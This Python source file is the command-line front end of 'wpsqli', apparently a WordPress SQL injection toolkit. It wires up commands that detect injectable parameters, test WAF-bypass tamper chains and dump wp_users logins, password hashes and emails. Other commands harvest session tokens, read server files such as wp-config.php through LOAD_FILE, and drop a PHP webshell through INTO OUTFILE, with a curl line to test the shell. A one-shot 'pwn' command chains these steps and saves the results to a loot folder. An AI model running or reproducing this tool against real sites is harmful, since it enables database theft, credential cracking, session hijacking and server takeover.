"""
Click-based CLI router. Every subcommand maps to a phase of the SQLi workflow.

COMMAND MATRIX
==============
Recon            : scan, enum, fingerprint
Detection        : detect, fuzz, tamper-test
Exploitation     : exploit, dump, dbs, tables, columns
Post-exploit     : shell, hashes, sessions, file-read
Auth utilities   : auth-login
Workflow         : pipeline, replay, report
Wordlist tools   : wordlist
"""
import json
import click
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.columns import Columns
from rich.text import Text

from wpsqli.targets.fingerprint import WPFingerprinter
from wpsqli.targets.enumerator import Enumerator
from wpsqli.engines.detector import Detector
from wpsqli.engines.exploiter import Exploiter
from wpsqli.engines.extractor import WP_QUERIES, list_queries
from wpsqli.engines.waf_tester import WAFBypassTester
from wpsqli.post_exploit.hash_export import HashExporter
from wpsqli.post_exploit.shell_drop import WebshellDropper
from wpsqli.post_exploit.session_harvester import SessionHarvester
from wpsqli.reports.writer import ReportWriter
from wpsqli.utils.session import build_session
from wpsqli.utils.auth import WPAuthenticator
from wpsqli.utils import wordlist as wl

console = Console()


BANNER = r"""
 __        ______  ____   ___  _     ___
 \ \      / /  _ \/ ___| / _ \| |   |_ _|
  \ \ /\ / /| |_) \___ \| | | | |    | |
   \ V  V / |  __/ ___) | |_| | |___ | |
    \_/\_/  |_|   |____/ \__\_\_____|___|
       WordPress SQL Injection Toolkit
              by Christ Jalabi
"""


COMMAND_GROUPS = [
    ("Recon",          [("scan",        "Quick fingerprint: WP version, theme, plugins, REST"),
                        ("enum",        "Deep enum: REST users, /?author=N, plugins, themes"),
                        ("fingerprint", "scan + enum combined")]),
    ("Detection",      [("detect",      "Probe injection vectors (union/boolean/time/error)"),
                        ("fuzz",        "Brute payload fuzzing using bundled/custom wordlist"),
                        ("tamper-test", "Find WAF-bypass tamper chains that succeed")]),
    ("Exploitation",   [("exploit",     "Extract data via chosen technique"),
                        ("dump",        "One-shot harvest: version, users, schema, caps"),
                        ("dbs",         "List databases visible to DB user"),
                        ("tables",      "List tables in current/specified database"),
                        ("columns",     "List columns of a given table")]),
    ("Post-Exploit",   [("shell",       "Drop PHP webshell via INTO OUTFILE"),
                        ("hashes",      "Convert dump output → hashcat/john format"),
                        ("sessions",    "Harvest session_tokens from wp_usermeta"),
                        ("file-read",   "Read server-side files via LOAD_FILE()")]),
    ("Auth",           [("auth-login",  "Log into WP and stash the cookie")]),
    ("Workflow",       [("pipeline",    "Full chain: scan → enum → detect-all → auto-exploit"),
                        ("pwn",         "Targeted one-shot: scan → enum → detect → exploit + playbook"),
                        ("gui",         "Launch the Flask web dashboard for pwn runs"),
                        ("replay",      "Re-fire payloads from saved findings"),
                        ("report",      "Render findings → HTML / Markdown")]),
    ("Wordlist",       [("wordlist",    "Inspect / filter SQLi payload wordlist")]),
]


def _show_overview():
    """Print banner + command matrix + payload tag stats. Triggered when
    `wpsqli` is invoked with no subcommand."""
    console.print(Text(BANNER, style="bold magenta"))

    # ---- Functions / commands ------------------------------------------------
    cmd_table = Table(title="Functions", header_style="bold cyan",
                      title_style="bold cyan", show_lines=False, expand=True)
    cmd_table.add_column("Group",   style="bold yellow", no_wrap=True)
    cmd_table.add_column("Command", style="bold green",  no_wrap=True)
    cmd_table.add_column("Purpose", style="white")
    for group, cmds in COMMAND_GROUPS:
        first = True
        for name, desc in cmds:
            cmd_table.add_row(group if first else "", name, desc)
            first = False
        cmd_table.add_row("", "", "")
    console.print(cmd_table)

    # ---- Payload tag stats ---------------------------------------------------
    try:
        s = wl.stats()
        pl_table = Table(title=f"Payloads — {s['total']} total",
                         header_style="bold cyan", title_style="bold cyan")
        pl_table.add_column("Tag",   style="bold green")
        pl_table.add_column("Count", justify="right", style="white")
        pl_table.add_column("Tag",   style="bold green")
        pl_table.add_column("Count", justify="right", style="white")
        items = sorted(s["by_tag"].items(), key=lambda x: -x[1])
        half = (len(items) + 1) // 2
        left, right = items[:half], items[half:]
        for i in range(half):
            l_tag, l_n = left[i]
            r_tag, r_n = right[i] if i < len(right) else ("", "")
            pl_table.add_row(l_tag, str(l_n), r_tag, str(r_n) if r_n != "" else "")
        console.print(pl_table)
    except Exception as e:
        console.print(f"[red]Could not load payload stats:[/] {e}")

    # ---- Quick Start guide -------------------------------------------------
    console.print(Panel(
        "[bold]How to scan a WordPress site and find SQLi[/], step by step.\n"
        "Each step is a single command. Replace [cyan]TARGET[/] with the URL "
        "(or vulnerable endpoint) you're testing.\n\n"

        "[bold yellow]Step 1 — Recon: what's the target running?[/]\n"
        "  [cyan]wpsqli scan -u TARGET --out scan.json[/]\n"
        "  → WordPress version, theme, PHP version, REST status, "
        "info-leak files\n\n"

        "[bold yellow]Step 2 — Enumerate: what plugins / users are exposed?[/]\n"
        "  [cyan]wpsqli enum -u TARGET --out enum.json[/]\n"
        "  → installed plugins/themes, REST user listing, "
        "[dim]/?author=N[/] enum\n\n"

        "[bold yellow]Step 3 — Detect: where are the injection points?[/]\n"
        "  [cyan]wpsqli detect -u 'TARGET?id=1' --param id --out detect.json[/]\n"
        "  → fires payloads tagged ERROR / BOOLEAN / UNION / TIME at the "
        "[cyan]id[/] param,\n"
        "    reports any that trigger SQL evidence in the response\n\n"

        "[bold yellow]Step 4 — Exploit: extract the data[/]\n"
        "  [cyan]wpsqli exploit -u 'TARGET?id=1' --param id --technique union "
        "\\\n               --dump wp_users --columns "
        "'user_login,user_pass,user_email'[/]\n"
        "  → multi-context UNION probe → column count → reflected column → "
        "dump rows\n\n"

        "[bold green]Or just one command for the whole chain:[/]\n"
        "  [cyan]wpsqli pwn -u 'TARGET?id=1' --param id --out-dir ./loot[/]\n"
        "  → runs scan → enum → detect → exploit, writes [yellow]playbook.json[/] "
        "+ auto [yellow]REPORT.md[/]\n\n"

        "[bold green]Or run it in a browser:[/]\n"
        "  [cyan]pipx inject wpsqli flask[/]   [dim]# one-time[/]\n"
        "  [cyan]wpsqli gui --port 5050[/]      [dim]# → http://127.0.0.1:5050/[/]\n\n"

        "[dim]Need a vulnerable target to practice on? See "
        "[bold]lab/labvuln/[/] in this repo.[/]\n"
        "[dim]Need help on a specific command? Run [bold]wpsqli <cmd> --help[/].[/]",
        border_style="magenta", title="[bold magenta]Quick Start[/]",
        title_align="left"))


# =============================================================================
# ROOT
# =============================================================================
@click.group(invoke_without_command=True)
@click.option("--proxy", default=None, help="HTTP proxy (e.g. http://127.0.0.1:8080 for Burp)")
@click.option("--cookie", default=None, help="Cookie header for authenticated tests")
@click.option("--user-agent", default=None, help="Override User-Agent string")
@click.option("--threads", default=8, type=int, help="Concurrent worker threads")
@click.option("--timeout", default=15, type=int, help="Request timeout (seconds)")
@click.option("--verbose", "-v", is_flag=True)
@click.pass_context
def cli(ctx, proxy, cookie, user_agent, threads, timeout, verbose):
    """wpsqli — WordPress SQL injection toolkit."""
    ctx.ensure_object(dict)
    if ctx.invoked_subcommand is None:
        _show_overview()
        return
    ctx.obj["session"] = build_session(proxy=proxy, cookie=cookie,
                                       user_agent=user_agent, timeout=timeout)
    ctx.obj["threads"] = threads
    ctx.obj["verbose"] = verbose


# =============================================================================
# RECON
# =============================================================================
@cli.command()
@click.option("-u", "--url", required=True, help="Target WP base URL")
@click.option("--out", default=None, help="Save fingerprint JSON")
@click.pass_context
def scan(ctx, url, out):
    """Quick fingerprint: WP version, theme, plugins, REST endpoints."""
    info = WPFingerprinter(ctx.obj["session"]).run(url)
    console.print_json(data=info)
    if out:
        ReportWriter.json(info, out)


@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--max-author-id", default=20, type=int)
@click.option("--out", default=None)
@click.pass_context
def enum(ctx, url, max_author_id, out):
    """Deep enumeration: users (REST + author scan), plugins, themes."""
    e = Enumerator(ctx.obj["session"])
    data = {
        "users_rest": e.users_rest(url),
        "users_author": e.users_author_scan(url, max_id=max_author_id),
        "plugins": e.plugins(url),
        "themes": e.themes(url),
    }
    console.print_json(data=data)
    if out:
        ReportWriter.json(data, out)


@cli.command()
@click.option("-u", "--url", required=True)
@click.pass_context
def fingerprint(ctx, url):
    """Alias for scan + enum combined."""
    fp = WPFingerprinter(ctx.obj["session"]).run(url)
    en = Enumerator(ctx.obj["session"]).run(url)
    console.print_json(data={"fingerprint": fp, "enumeration": en})


# =============================================================================
# DETECTION
# =============================================================================
@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--all", "all_vectors", is_flag=True)
@click.option("--vector", multiple=True)
@click.option("--param", multiple=True)
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--out", default=None)
@click.pass_context
def detect(ctx, url, all_vectors, vector, param, method, out):
    """Detect injection points across WP vectors."""
    det = Detector(ctx.obj["session"], threads=ctx.obj["threads"])
    findings = det.run(url=url,
                       vectors=list(vector) if vector else (None if all_vectors else ["generic"]),
                       params=list(param), method=method, all_vectors=all_vectors)
    for f in findings:
        console.print(f"[bold red][+][/] {f.vector} | {f.param} | {f.technique} | {f.evidence}")
    if out:
        ReportWriter.auto(findings, out)


@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--param", default="id")
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--wordlist", default=None, help="Custom payload wordlist")
@click.option("--tags", default=None, help="Comma-separated tag filter (BOOLEAN,UNION,...)")
@click.pass_context
def fuzz(ctx, url, param, method, wordlist, tags):
    """Brute-force payload fuzzing using the bundled or custom wordlist."""
    tag_filter = [t.strip().upper() for t in tags.split(",")] if tags else None
    payloads = wl.load(path=wordlist, tags=tag_filter)
    console.print(f"[cyan]Loaded {len(payloads)} payloads[/]")

    det = Detector(ctx.obj["session"], threads=ctx.obj["threads"])
    hits = []
    for tag, p in payloads:
        t = {"vector": "fuzz", "method": method, "url": url, "param": param}
        r = det._send(t, value=p)
        if r and det._has_sql_error(r.text):
            console.print(f"[bold red][+][/] [{tag}] {p!r}")
            hits.append({"tag": tag, "payload": p, "status": r.status_code})
    console.print(f"\n[green]Total triggers: {len(hits)}[/]")


@cli.command("tamper-test")
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--base-payload", default="' OR 1=1-- -")
@click.option("--max-combo", default=2, type=int, help="Max tampers to chain")
@click.pass_context
def tamper_test(ctx, url, param, method, base_payload, max_combo):
    """Find which WAF-bypass tamper combinations succeed against the target."""
    t = WAFBypassTester(ctx.obj["session"], base_payload=base_payload)
    results = t.test(url, param, method, max_combo=max_combo)
    table = Table(title="Tamper combinations")
    table.add_column("Tampers"); table.add_column("Status"); table.add_column("Triggered")
    for r in results:
        table.add_row("+".join(r["tampers"]), str(r["status"]), str(r["triggered"]))
    console.print(table)


# =============================================================================
# EXPLOITATION
# =============================================================================
@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--technique", required=True,
              type=click.Choice(["union", "boolean", "time", "error", "stacked"]))
@click.option("--dump", default=None, help="Table to dump (e.g. wp_users)")
@click.option("--extract", default=None, help="Custom SELECT (blind only)")
@click.option("--columns", default=None)
@click.option("--out", default=None)
@click.pass_context
def exploit(ctx, url, param, method, technique, dump, extract, columns, out):
    """Exploit a confirmed injection: dump or extract data."""
    res = Exploiter(ctx.obj["session"]).run(
        url=url, param=param, method=method, technique=technique,
        dump_table=dump, custom_query=extract, columns=columns)
    console.print(res.render())
    if out:
        ReportWriter.auto(res, out)


@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--technique", default="union")
@click.option("--out", default="dump.json")
@click.pass_context
def dump(ctx, url, param, method, technique, out):
    """One-shot WordPress data harvest: users, options, schema, version."""
    exp = Exploiter(ctx.obj["session"])
    bundle = {}
    for key in ["version", "current_user", "current_db", "schema",
                "wp_users", "wp_usermeta_caps"]:
        q = WP_QUERIES[key]
        r = exp.run(url=url, param=param, method=method,
                    technique=technique, custom_query=q)
        bundle[key] = r.extracted
        console.print(f"[green][+][/] {key}: {str(r.extracted)[:120]}")
    ReportWriter.json(bundle, out)
    console.print(f"\n[cyan]Saved → {out}[/]")


@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--technique", default="union")
@click.pass_context
def dbs(ctx, url, param, method, technique):
    """List all databases the DB user can see."""
    q = "SELECT GROUP_CONCAT(schema_name SEPARATOR 0x0a) FROM information_schema.schemata"
    res = Exploiter(ctx.obj["session"]).run(
        url=url, param=param, method=method, technique=technique, custom_query=q)
    console.print(res.render())


@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--db", default=None, help="DB name (default: current)")
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--technique", default="union")
@click.pass_context
def tables(ctx, url, param, db, method, technique):
    """List tables in a database."""
    where = f"table_schema='{db}'" if db else "table_schema=database()"
    q = f"SELECT GROUP_CONCAT(table_name SEPARATOR 0x0a) FROM information_schema.tables WHERE {where}"
    res = Exploiter(ctx.obj["session"]).run(
        url=url, param=param, method=method, technique=technique, custom_query=q)
    console.print(res.render())


@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--table", required=True)
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--technique", default="union")
@click.pass_context
def columns(ctx, url, param, table, method, technique):
    """List columns of a table."""
    q = (f"SELECT GROUP_CONCAT(column_name SEPARATOR 0x0a) "
         f"FROM information_schema.columns WHERE table_name='{table}'")
    res = Exploiter(ctx.obj["session"]).run(
        url=url, param=param, method=method, technique=technique, custom_query=q)
    console.print(res.render())


# =============================================================================
# POST-EXPLOIT
# =============================================================================
@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--columns", "col_count", required=True, type=int,
              help="Column count of vulnerable query")
@click.option("--reflect", "reflect_col", required=True, type=int,
              help="Column index that reflects in the response")
@click.option("--shell-kind", default="minimal",
              type=click.Choice(["minimal", "post", "named", "b374k_stub"]))
@click.option("--target-path", default="/var/www/html/wp-content/uploads/s.php")
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.pass_context
def shell(ctx, url, param, col_count, reflect_col, shell_kind, target_path, method):
    """Drop a webshell via INTO OUTFILE (requires FILE privilege)."""
    payload = WebshellDropper.build_payload(col_count, reflect_col, shell_kind, target_path)
    console.print(f"[yellow]Payload:[/] {payload}")
    exp = Exploiter(ctx.obj["session"])
    exp._send(url, param, method, "1" + payload)
    console.print(f"[green]Attempted drop → {target_path}[/]")
    console.print(f"[cyan]Test with:[/] curl '{url.split('?')[0].rsplit('/',1)[0]}/uploads/s.php?0=id'")


@cli.command()
@click.option("--input", "input_file", required=True, help="JSON dump from `wpsqli dump`")
@click.option("--format", "fmt", default="hashcat", type=click.Choice(["hashcat", "john"]))
@click.option("--out", default="hashes.txt")
def hashes(input_file, fmt, out):
    """Convert a dump.json into hashcat- or john-ready hash file."""
    with open(input_file) as f:
        data = json.load(f)
    raw = str(data.get("wp_users", {}).get("result", "")) or str(data.get("wp_users", {}))
    rows = HashExporter.parse_dump(raw)
    if not rows:
        console.print("[red]No rows parsed. Check dump format.[/]")
        return
    if fmt == "hashcat":
        HashExporter.to_hashcat(rows, out)
    else:
        HashExporter.to_john(rows, out)
    algo = HashExporter.detect_algo(rows[0]["user_pass"])
    console.print(f"[green]Wrote {len(rows)} hashes → {out}[/]")
    console.print(f"[cyan]Algo:[/] {algo}")


@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--user-id", default=1, type=int)
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--technique", default="union")
@click.pass_context
def sessions(ctx, url, param, user_id, method, technique):
    """Harvest active session_tokens from wp_usermeta for a given user."""
    q = (f"SELECT meta_value FROM wp_usermeta "
         f"WHERE user_id={user_id} AND meta_key='session_tokens'")
    res = Exploiter(ctx.obj["session"]).run(
        url=url, param=param, method=method, technique=technique, custom_query=q)
    raw = str(res.extracted.get("result") or res.extracted)
    tokens = SessionHarvester.parse(raw)
    console.print_json(data={"user_id": user_id, "tokens": tokens})


@cli.command("file-read")
@click.option("-u", "--url", required=True)
@click.option("--param", required=True)
@click.option("--path", "remote_path", required=True,
              help="Remote file path (e.g. /var/www/html/wp-config.php)")
@click.option("--method", default="GET", type=click.Choice(["GET", "POST"]))
@click.option("--technique", default="union")
@click.pass_context
def file_read(ctx, url, param, remote_path, method, technique):
    """Read a server-side file via LOAD_FILE() (requires FILE privilege)."""
    q = f"SELECT LOAD_FILE('{remote_path}')"
    res = Exploiter(ctx.obj["session"]).run(
        url=url, param=param, method=method, technique=technique, custom_query=q)
    console.print(res.render())


# =============================================================================
# AUTH UTILITIES
# =============================================================================
@cli.command("auth-login")
@click.option("-u", "--url", required=True)
@click.option("--username", required=True)
@click.option("--password", required=True)
@click.option("--save-cookie", default=None, help="Write logged-in cookie to file")
@click.pass_context
def auth_login(ctx, url, username, password, save_cookie):
    """Authenticate to WordPress and stash the cookie for follow-up commands."""
    a = WPAuthenticator(ctx.obj["session"])
    ok, info = a.login(url, username, password)
    if ok:
        console.print(f"[green]Logged in[/] cookies={info}")
        if save_cookie:
            with open(save_cookie, "w") as f:
                f.write("; ".join(f"{k}={v}" for k, v in info.items()))
    else:
        console.print(f"[red]Login failed:[/] {info}")


# =============================================================================
# WORKFLOW
# =============================================================================
@cli.command()
@click.option("-u", "--url", required=True)
@click.option("--out", default="pipeline.json")
@click.pass_context
def pipeline(ctx, url, out):
    """Full automated chain: scan → enum → detect-all → dump first hit."""
    console.print("[cyan][1/4] scan[/]")
    fp = WPFingerprinter(ctx.obj["session"]).run(url)
    console.print("[cyan][2/4] enum[/]")
    en = Enumerator(ctx.obj["session"]).run(url)
    console.print("[cyan][3/4] detect[/]")
    findings = Detector(ctx.obj["session"], threads=ctx.obj["threads"]).run(
        url=url, all_vectors=True)
    bundle = {"fingerprint": fp, "enumeration": en,
              "findings": [f.__dict__ for f in findings]}
    if findings:
        console.print("[cyan][4/4] auto-exploit best finding[/]")
        best = max(findings, key=lambda f: f.confidence)
        res = Exploiter(ctx.obj["session"]).run(
            url=best.url, param=best.param, method=best.method,
            technique=best.technique, custom_query=WP_QUERIES["wp_users"])
        bundle["auto_exploit"] = res.__dict__
    ReportWriter.json(bundle, out)
    console.print(f"[green]Pipeline saved → {out}[/]")


# =============================================================================
# `wpsqli pwn` — opinionated one-shot end-to-end against a known-vulnerable URL
# =============================================================================
@cli.command()
@click.option("-u", "--url", required=True,
              help="Target URL including any query params that gate the handler")
@click.option("--param", default="id", show_default=True,
              help="Parameter to inject into")
@click.option("--method", default="GET",
              type=click.Choice(["GET", "POST"]), show_default=True)
@click.option("--out-dir", default="./loot", show_default=True,
              help="Directory to drop scan.json, enum.json, detect.json, "
                   "exploit_<table>.json, playbook.json, REPORT.md")
@click.option("--dump", default="wp_users", show_default=True,
              help="Table to extract on a successful UNION lock")
@click.option("--columns", default="user_login,user_pass,user_email",
              show_default=True,
              help="Columns to dump from --dump (comma-separated)")
@click.option("--skip-recon", is_flag=True,
              help="Skip scan + enum phases (target the URL directly)")
@click.pass_context
def pwn(ctx, url, param, method, out_dir, dump, columns, skip_recon):
    """End-to-end SQLi against a focused URL: scan → enum → detect → exploit.

    Designed for the case where you already know what to attack (e.g. you've
    found a vulnerable plugin endpoint) and want one command that runs the
    full chain and writes a teaching-quality artifact set.

    Differs from `pipeline` in that it: targets a specific URL/param (not
    --all WP vectors), uses the patched UNION dump path (not custom_query),
    records a per-phase playbook, and auto-renders REPORT.md.
    """
    import os
    import time
    from pathlib import Path

    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)

    playbook = {
        "command": "wpsqli pwn",
        "target": {"url": url, "param": param, "method": method},
        "started": time.strftime("%Y-%m-%dT%H:%M:%S"),
        "phases": [],
    }

    def phase(name, fn):
        console.print(f"\n[bold cyan]>>> {name}[/]")
        t0 = time.time()
        ok, summary, artifact = fn()
        dur = round(time.time() - t0, 2)
        playbook["phases"].append({
            "name": name, "ok": ok, "duration_s": dur,
            "summary": summary, "artifact": artifact,
        })
        return ok, summary

    # ---- 1. SCAN ------------------------------------------------------------
    def _scan():
        if skip_recon:
            return True, "skipped (--skip-recon)", None
        fp = WPFingerprinter(ctx.obj["session"]).run(url)
        path = str(out / "scan.json")
        ReportWriter.json(fp, path)
        return True, f"WP={fp.get('wordpress_version','?')}, " \
                     f"PHP={fp.get('php_version','?')}", path

    phase("scan", _scan)

    # ---- 2. ENUM ------------------------------------------------------------
    def _enum():
        if skip_recon:
            return True, "skipped (--skip-recon)", None
        en = Enumerator(ctx.obj["session"]).run(url)
        path = str(out / "enum.json")
        ReportWriter.json(en, path)
        plugin_count = len(en.get("plugins", []) or [])
        return True, f"plugins={plugin_count}", path

    phase("enum", _enum)

    # ---- 3. DETECT ----------------------------------------------------------
    findings = []

    def _detect():
        nonlocal findings
        det = Detector(ctx.obj["session"], threads=ctx.obj["threads"])
        # Use the generic vector — preserves the URL's query string verbatim
        # (the bug fix that made detect light up against admin-ajax-style sinks).
        findings = det.run(url=url, vectors=["generic"],
                           params=[param], method=method)
        path = str(out / "detect.json")
        ReportWriter.json(findings, path)
        for f in findings:
            console.print(f"  [bold red][+][/] {f.technique} "
                          f"(conf={f.confidence}) {f.evidence}")
        techniques = sorted({f.technique for f in findings})
        return bool(findings), f"{len(findings)} findings: {techniques}", path

    detect_ok, _ = phase("detect", _detect)

    # ---- 4. EXPLOIT ---------------------------------------------------------
    def _exploit():
        # Always try UNION first (richest extraction). If detect found ERROR
        # but no UNION (common for integer-context targets where detect's UNION
        # probe still has the legacy string-context bug), try UNION anyway —
        # the patched exploiter probes both contexts.
        techniques_to_try = ["union"]
        # Add fallbacks if UNION doesn't find a column count
        for f in findings:
            if f.technique in ("error", "boolean") and f.technique not in techniques_to_try:
                techniques_to_try.append(f.technique)

        last_result = None
        for tech in techniques_to_try:
            console.print(f"  [yellow]>>>[/] trying technique={tech}")
            res = Exploiter(ctx.obj["session"]).run(
                url=url, param=param, method=method, technique=tech,
                dump_table=dump if tech == "union" else None,
                columns=columns)
            last_result = res
            ex = res.extracted
            console.print(f"    extracted keys: {list(ex.keys())}")
            # Success = we got a column count AND a dump (for union) OR
            # any extracted leak (for error/boolean).
            success = (
                (tech == "union" and ex.get("column_count") and
                 (f"{dump}_dump" in ex or ex.get("mysql_version")))
                or (tech in ("error", "boolean") and len(ex) > 0
                    and any(v for v in ex.values()))
            )
            if success:
                path = str(out / f"exploit_{dump}.json")
                ReportWriter.json(res, path)
                console.print(f"  [bold green][+][/] {tech} landed → {path}")
                return True, f"{tech} OK, keys={list(ex.keys())}", path

        path = str(out / f"exploit_{dump}.json")
        if last_result is not None:
            ReportWriter.json(last_result, path)
        return False, "no technique extracted data", path

    if detect_ok:
        phase("exploit", _exploit)
    else:
        playbook["phases"].append({
            "name": "exploit", "ok": False, "duration_s": 0.0,
            "summary": "skipped (no detect findings)", "artifact": None,
        })

    # ---- 5. PLAYBOOK + REPORT ----------------------------------------------
    playbook["finished"] = time.strftime("%Y-%m-%dT%H:%M:%S")
    pb_path = out / "playbook.json"
    pb_path.write_text(json.dumps(playbook, indent=2, default=str))

    rpt_path = out / "REPORT.md"
    rpt_path.write_text(_render_pwn_report(playbook))

    console.print(f"\n[green]playbook → {pb_path}[/]")
    console.print(f"[green]report   → {rpt_path}[/]")
    console.print(f"[bold cyan]done.[/] {len(playbook['phases'])} phases, "
                  f"{sum(p['duration_s'] for p in playbook['phases']):.1f}s total")


def _render_pwn_report(pb: dict) -> str:
    """Render a minimal but useful Markdown report from the playbook dict."""
    lines = [
        "# wpsqli pwn — auto-generated report",
        "",
        f"- **Target:** `{pb['target']['url']}`",
        f"- **Param:** `{pb['target']['param']}` ({pb['target']['method']})",
        f"- **Started:** {pb['started']}",
        f"- **Finished:** {pb.get('finished','?')}",
        "",
        "## Phases",
        "",
        "| # | Phase | OK | Duration | Summary | Artifact |",
        "|---|---|---|---|---|---|",
    ]
    for i, p in enumerate(pb["phases"], 1):
        ok = "✓" if p["ok"] else "✗"
        art = f"`{p['artifact']}`" if p.get("artifact") else "—"
        lines.append(f"| {i} | {p['name']} | {ok} | {p['duration_s']}s | "
                     f"{p['summary']} | {art} |")
    lines.append("")
    lines.append("## Notes")
    lines.append("")
    lines.append("- Re-run with `--skip-recon` to bypass scan/enum on follow-up runs.")
    lines.append("- Full extraction details live in `exploit_<table>.json`.")
    lines.append("- Per-finding evidence + payload strings live in `detect.json`.")
    return "\n".join(lines) + "\n"


# =============================================================================
# `wpsqli gui` — Flask dashboard wrapper around `pwn`
# =============================================================================
@cli.command()
@click.option("--host", default="127.0.0.1", show_default=True,
              help="Bind address. Use 0.0.0.0 to expose on the network "
                   "(don't do that if the box is reachable from anything you "
                   "don't trust — there's no auth on the dashboard).")
@click.option("--port", default=5000, show_default=True, type=int)
@click.option("--runs-root", default=None,
              help="Where to drop per-run artifact directories. "
                   "Default: $HOME/Desktop/wpsqli-loot/gui-runs")
@click.option("--debug", is_flag=True,
              help="Enable Flask debug mode (auto-reload + tracebacks)")
def gui(host, port, runs_root, debug):
    """Launch the wpsqli web dashboard. Visit http://<host>:<port>/ in a browser."""
    from wpsqli.gui import create_app
    app = create_app(runs_root=runs_root)
    console.print(f"[bold magenta]wpsqli gui[/]  →  "
                  f"[cyan]http://{host}:{port}/[/]")
    console.print(f"  runs root: [yellow]{app.config['RUNS_ROOT']}[/]")
    console.print(f"  [dim]no auth — bind only to localhost unless you really "
                  f"mean it[/]")
    app.run(host=host, port=port, debug=debug, use_reloader=False)


@cli.command()
@click.option("--input", "input_file", required=True,
              help="Previous report (json/findings) to replay")
@click.option("--out", default=None)
@click.pass_context
def replay(ctx, input_file, out):
    """Replay payloads from a saved findings file."""
    with open(input_file) as f:
        data = json.load(f)
    findings = data if isinstance(data, list) else data.get("findings", [])
    det = Detector(ctx.obj["session"])
    confirmed = []
    for f in findings:
        t = {"vector": f["vector"], "method": f["method"],
             "url": f["url"], "param": f["param"]}
        r = det._send(t, value="1" + f["payload"])
        ok = r is not None and (det._has_sql_error(r.text) or r.status_code == 200)
        confirmed.append({**f, "still_vulnerable": ok})
        console.print(f"{'✓' if ok else '✗'} {f['url']} :: {f['param']}")
    if out:
        ReportWriter.json(confirmed, out)


@cli.command()
@click.option("--input", "input_file", required=True)
@click.option("--out", required=True, help="Output path (.json/.html/.md)")
def report(input_file, out):
    """Render a findings file into another format (md/html/json)."""
    with open(input_file) as f:
        data = json.load(f)
    ReportWriter.auto(data, out)
    console.print(f"[green]→ {out}[/]")


# =============================================================================
# WORDLIST TOOLS
# =============================================================================
@cli.command()
@click.option("--list", "list_mode", is_flag=True, help="List available tags")
@click.option("--stats", "stats_mode", is_flag=True, help="Show counts by tag")
@click.option("--show-tag", default=None, help="Print all payloads under a tag")
@click.option("--path", default=None, help="Custom wordlist path")
def wordlist(list_mode, stats_mode, show_tag, path):
    """Inspect / filter the bundled SQLi payload wordlist."""
    if list_mode:
        for t in wl.list_tags(path=path):
            console.print(t)
        return
    if stats_mode:
        s = wl.stats(path=path)
        table = Table(title=f"Wordlist stats — total {s['total']}")
        table.add_column("Tag"); table.add_column("Count", justify="right")
        for tag, n in sorted(s["by_tag"].items(), key=lambda x: -x[1]):
            table.add_row(tag, str(n))
        console.print(table)
        return
    if show_tag:
        for tag, p in wl.load(path=path, tags=[show_tag.upper()]):
            console.print(p)
        return
    console.print("[yellow]Use --list, --stats, or --show-tag NAME[/]")


if __name__ == "__main__":
    cli(obj={})
